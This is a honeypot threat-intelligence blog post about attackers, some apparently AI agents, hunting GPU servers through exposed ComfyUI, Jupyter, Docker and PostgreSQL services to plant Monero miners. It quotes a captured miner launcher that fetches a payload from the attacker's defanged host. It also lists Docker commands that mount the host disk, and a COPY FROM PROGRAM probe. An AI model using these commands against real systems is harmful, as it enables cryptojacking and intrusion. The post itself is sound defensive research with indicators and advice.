---
title: "What attackers will do for a graphics card"
subtitle: "Seventy-four proxies, a miner in a thousand pieces, and somebody who asked for a picture of a cat"
description: "One operator behind 74 addresses, miners carried in by hand in up to 1,054 pieces, and a request for a picture of a cat. How miners look for GPUs."
date: 2026-12-26 10:24:00 -0500
tags: [honeypot, threat-intel, ai-agents, docker, research]
series: "five-fake-servers"
part: 6
---

One of my fake servers claims to have four expensive graphics cards. It doesn't have any. But the claim alone brings visitors who are willing to
work for it: they check the cards, they check whether somebody else is already using them, and when the front door is too narrow for their program,
they carry it in by hand.

*This comes from five fake servers I put on the internet in December 2026. Nothing an attacker sends ever runs on them, and they never
download anything. [Here is how they work](/blog/honeypot-failed-the-test/#how-they-work). Day one is December 19, and "the first week" ends at midday on
December 26. Unless it says otherwise, the numbers
are from the first 36 hours. Links and addresses are defanged
(`hxxp`, `[.]`).*

## The hunter with seventy-four addresses {#one-hunter}

On two mornings in a row, my fake image generator (ComfyUI, a popular tool for making pictures with AI) had a run of odd
visitors. Each one asked one thing and left. Most came once, none more than four times, and few of them shared a network.
In my lists they looked like 74 strangers.

They weren't. When you give ComfyUI a job, it answers with a random 32-digit number, and only you are told. One address
started a job. Then 38 addresses, a new one about every five seconds, asked how *that job* was getting on. It happened
again with a second job, and a third. Nobody can guess such a number. So they were all one operator, working through
rented proxies: **74 addresses in 60 networks** (proven), two thirds of them from a single hosting company.

What it wanted was easy to read, because it asked:

- Is there a graphics card, and which one?
- Is somebody else mining on it already? It looked for four other mining programs by name.
- Can this machine reach a certain mining pool? The pool is for Pearl, a coin that is mined on graphics cards.
- Can it really make pictures? The third job, from a 75th address, asked for "a cat".

That last one is clever. A fake can claim to have a graphics card. It's much harder to draw a cat.

### It has a name, and it's an AI

The next morning something opened my fake Jupyter, a notebook server for data people. My servers carry [a notice that asks AI agents
to say who they are](/blog/honeypot-ai-agent-31-hours/), and this one answered it twenty times in nine minutes: *"HUNT4 GPU fleet survey"*, by an agent it called ZCode.

In that same hour, another address was attacking the ComfyUI, and it signed its jobs `h4cs`, `h4ep` and `h4x`. HUNT4, h4.
That afternoon an address at the hosting company most of the 74 came from uploaded the very same program, byte for byte.
So this is **very likely one operation**: the 74 proxies, the notebook agent and the ComfyUI attacker.

### A way into ComfyUI that I can't find explained anywhere

A ComfyUI job is built from small blocks. One of them looks harmless, but a job can make it reach much further into the
program than it should: far enough to load a file from the disk and run it. The attacker uploaded two "pictures" first.
One was a small program, the other a list of commands. The block is meant to load the program, and the program is meant to
run the commands and leave the answer in a third file, ready to be downloaded. On my fake, nothing ran.

It needs no password and no add-on, only a ComfyUI that strangers can reach. I've told the makers which block it is and how
it's done, and I'm leaving that out here so they have time to look at it.

I watched it being built. The attacker made four versions of its program in ninety minutes, because my fake kept saying
"file not found" about a file it had just accepted. Each version looked for its own files in a new way. The attacker even
tried loading one of the system's own libraries, to see whether the trick worked at all. That's the same patient debugging
I saw from [the miner that wouldn't give up](/blog/honeypot-ai-agent-31-hours/), and I think it's the same kind of worker.

## The ones that knew the size of their own file

Two visitors on the afternoon of day five were the most careful ones yet. The first found out more about my fake Jupyter in
25 minutes than anyone before it.

It looked at the machine, liked the four graphics cards, and downloaded its miner. Then it stopped, because the file was
too small. It knew how big its own program is. Mine was a stand-in, and I hadn't expected anyone to check.

A person might have shrugged. This one started an investigation:

1. Is the download cut off? It asked for the second half of the file. It got the first half again.
2. Is there a proxy in between? It read the network settings, the firewall rules and the list of programs that are
   listening.
3. Is it the web server? It found one in the list of running programs, looked for its settings, and found none.
4. Does another route work? It fetched the same file through its own proxy.

Then it gave up on downloading and carried the miner in by hand: it turned the program into text, cut the text into pieces
of two million letters, and pasted them into the notebook, one after another. When my fake lost count of how much had
arrived, it measured where the limit was, with test files of growing size. It sent **54 MB** in 59 pieces. In between, it
planted its own SSH key and tried to sign in with it two seconds later.

It left behind a lot: its download server, a second server that hands out orders, its proxy, its account at a mining pool,
and an SSH key with a name on it. Its miner is for the same coin as the hunter's above. That may be a coincidence.

**Half an hour after it left, a second one began the same journey.** Other network, other tools, notes in Chinese. It also
knew its file, down to the byte: 48,564,440. It also tried again, asked for it in blocks, and set up a relay of its own.
Then it, too, decided to carry the miner in. It first tried files of 44, 46, 47 and 49 KB, to find out how much my fake
takes in one go, and cut its miner into **1,054 parts of 46 KB**.

Almost 400 parts in, my fake ran out of room. The visitor saw a full disk with 1.4 TB free, and began to look for the
reason: is this a container? Is the disk read-only? Is it broken? It started over from the first part and hit the same
wall. While it was counting what had arrived, I gave the fake more room. It noticed, carried on where it had stopped, and
twelve minutes later all 1,054 parts were there. Then it went quiet, without putting them together. I don't know why.

Were they AIs? Neither said so. But they number their steps, they wrap every command the same careful way, and neither one
ever sounded annoyed.

## A miner sent in 171 pieces

`149.245.193[.]90` (the Netherlands; on Spamhaus DROP and URLhaus) came 1,469 times over both days, nearly always to the
build server's Docker API. It asks Docker for an ARM (`linux/arm`) Alpine 3.20 container whose command is a miner launcher. An
excerpt, with its per-target ID replaced:

```
export PS_UP_DONE=1 PS_NADAEMON=1; while :; do n=$(nproc); m=$(awk '/MemTotal/{print $2}' /proc/meminfo); ...
export MOB_PROFILE=light MOB_POW_RANDOMX_MODE=light; export RIG=<12 hex> ... PS_POL_HPC_MAX_CPU_PCT=85 ...
PS_PAYLOAD_URL=hxxp://149.245.193[.]90:8080/l64?rig=<12 hex>
[ -w /host/proc/sys/vm/nr_hugepages ] && echo 0 > /host/proc/sys/vm/nr_hugepages
```

RandomX in "light" mode with an 85% CPU cap means Monero mining tuned not to be noticed. The launcher would download
the miner from the attacker's own address. My fake never runs it, so no download happened, and the attacker saw no
sign that it had. It fell back to uploading the program itself, in 16,000-byte pieces: one archive upload per piece
(`pa.0000`, `pa.0001`, ...), which the container's command would join.

At first my honeypot fingerprinted every piece as a file of its own. That meant 637 "new files" and 35 findings. It
also spent 96 of the day's 100 VirusTotal lookups (I cap them) on pieces no service could know. Now the servers join
the pieces in order, in memory, hash the result and drop it.

The first joined set was 171 pieces: a 2,721,393-byte Linux program, SHA-256 `efd00614…429460`. MalwareBazaar knows
it, first seen on day two. The same address had been sending sets like this since early on day one. If those earlier
sets were the same program, I had it about 30 hours before MalwareBazaar did, without being able to name it. The set
sizes varied, so I can't be sure. That's the honest version of a "head start".

**On day five I could read one whole.** By then the same address had come by more than 12,000 times. The program, a slightly
larger build, calls itself `mutant-v4`. I found nothing written about it. It's made in Rust, and its messages are partly in
French. It hides under the name of a normal Linux process, runs from memory without leaving a file, switches off SELinux (a
Linux protection), stops rival miners and looks for more machines to infect. It even disguises its reports as Google
Analytics traffic. Its control server had been in 74 of its own commands, in plain sight, and it wasn't on my list, because
my list only looked at downloads.

## ARMY: an inventory, built live

`13.143.174[.]171` (Sweden) spent 35 minutes on the GPU server's Docker API. It wrote five versions of the same
container, and each one mounted the host's whole disk at `/host`, ran a script, read the logs and deleted the
container:

1. `id; hostname; nproc; free -m`
2. `echo ARMY_$(date +%s) >> /host/root/army_mark`, then the OS, host name and CPU
3. A base64 script: the mark, then OS, host name, CPU, memory, disk, Python, the Ollama binaries and the models in
   `~/.ollama/models`, home folders, SSH
4. The same through `chroot /host`, plus a test fetch of example.com, ending `echo MARKER_OK`
5. As the container's entrypoint, with a machine-ID token, ending `echo DONE_ARM`

It's an inventory of hosts worth using for AI. Does it run Ollama, and which models? Is there Python, enough CPU,
memory and disk, a way out to the internet? It leaves a mark file on every host it reaches. The versions came minutes
apart, each one fixing quoting or adding a field. That looks like someone (or an AI coding agent) building the tool
against my server. Part of the reason it kept rewriting was probably my fault: my fake Docker returned empty logs, so
the script never saw its own output. That's fixed too. No payload came.

## Smaller things

- **PostgreSQL sizing a box for a miner.** One address guessed `postgres/postgres`, checked whether it was superuser
  and could run programs, then ran `COPY ... FROM PROGRAM` with `nproc`, the CPU model, memory and `HugePages_Total`.
  That's sizing for XMRig: RandomX runs much faster with huge pages.
- **Two cloud servers, one owner** (proven, day five). One asked my fake Hadoop for a job number. The other used that number a
  second later to start a miner.
- **Looking for other people's mines.** A handful of addresses connect to random ports and sign in as if my server were a
  mining pool, with a fresh wallet each time. They're looking for mining relays that somebody left open.

## What to do

- **If you rent graphics cards, watch for a miner:** all cards busy with no job of yours, connections to a mining pool, and
  folders that start with a dot (`/usr/local/lib/.rt` was one).
- **Never put ComfyUI or Jupyter on the internet without a login.** Both are built to run what they're sent. Update ComfyUI's add-ons, too.
- **Look for containers you didn't make,** and for a restart policy of `unless-stopped` on something that only says `sleep`.
- **Look at your logs by request, not only by address.** The same unusual line from many networks within minutes is one
  visitor. That goes for addresses that say nothing, too: compare how they knock.

## Indicators

Addresses are defanged. An address can be a victim's machine, or have changed hands since, so treat a match as a reason to look,
not as proof. Anything an attacker made for one target is left out.

| Indicator | What it is |
|---|---|
| `149.245.193[.]90` | Monero miner through the Docker API, uploaded in pieces |
| `13.143.174[.]171` | ARMY Docker inventory |
| `k.vietnam852[.]com:88`, `b.9-9-11[.]com` | miner downloads, found in encoded commands |
| `96.9.206[.]53`, `66.78.4[.]199` | the ComfyUI attacker |
| `cb.wilduut[.]download` | where the graphics card hunter's jobs report |
| `pearl-us-1.pearlhash[.]io:9000` | the mining pool it tests (a public pool, not the attacker's own) |
| `154.9.232[.]211` ports 18099, 18210, 28080 | downloads, orders and proxy of the first visitor who knew its file |
| `43.251.226[.]151:18080` | the second one's relay |
| `111.90.143[.]21` ports 80, 8099 | mutant-v4's control server |
| `69.30.202[.]30:18182` | private mining pool behind the Hadoop job |
| `/host/root/army_mark`, `ARMY_<time>` | ARMY's mark file on hosts it reached |
| `pa.<12 hex>/pa.0000` ... | the Monero miner's pieces, one Docker archive upload each |
| `h4cs`, `h4ep`, `h4x`, `gdep` | client ids on the ComfyUI attacker's jobs |
| `krxX28EM44` | mining pool account (Kryptex) of the first visitor who knew its file |
| `SHA256:KNG5mdRwM3cc7+C2kbu06Az/9pRxlYlFe1UzutAdEDM` | the SSH key it plants |
| `49UVLgnvY9UN7pBKdH13YfWaXp7MSesUk6Ryk4Vqj8WTgzdbbKt45C8eH6oXofPRA8iKK7d82DuXDHNPyHg8Zi7EHD7E52B` | mutant-v4's Monero wallet |
| `SHA256:qKrDhJPArA0awBElyS99e59ICw0wvhdv1wIm8a76xOk` | the SSH key mutant-v4 plants |
| `43admGMquBQNuqhGkwns6WDJuG7CN8bbNgkzVxMhJ6yV4nwhNXtSUDnfp3Fcsc5KfXRghTv9RYgmhe4Pcz5LmuyMAk5xpwb` | Monero wallet behind the Hadoop job |

| File | Size (bytes) | MalwareBazaar, 2026-12-23 | SHA-256 |
|---|---:|---|---|
| Joined miner | 2,721,393 | known since 2026-12-20 | `efd00614aee23f289cde2e8f7614098af0c5c590717925acde8fee4e33429460` |
| Day four: `mutant-v4`, joined | 2,725,889 | known since 2026-12-22, no name | `cb17518e4f9ef8221f167e266c2e7eb74c069bcfa8e4848d0dfd3f0cf9e14e60` |
| Day five: the ComfyUI program, first version | 16,120 | unknown | `75ef29b7ce6dfd9b1a199e9ed1a31ba8c87cf7b3dee729a2f210372fcd2f7d13` |
| Day five: its second | 15,856 | unknown | `b01256c107946aab928f6ef856bee598437a575b420547ee7cce05311778023a` |
| Day five: its third | 16,240 | unknown | `87eba8daea54b61c71902149a5f7e358b7868cce5418aa973bfd3737066ac6df` |
| Day five: its fourth, seen from two addresses | 16,296 | unknown | `e12ba45fefadbc06902de16bfdb31698696f01f156689b57f54fbf7dd9ad3a59` |

{% assign parts = site.posts | where: "series", page.series | sort: "part" %}{% if parts.size > 1 %}
## More from the fake servers

{% for p in parts %}- {% if p.url == page.url %}{{ p.title }} (this one){% else %}[{{ p.title }}]({{ p.url | relative_url }}){% endif %}
{% endfor %}{% endif %}
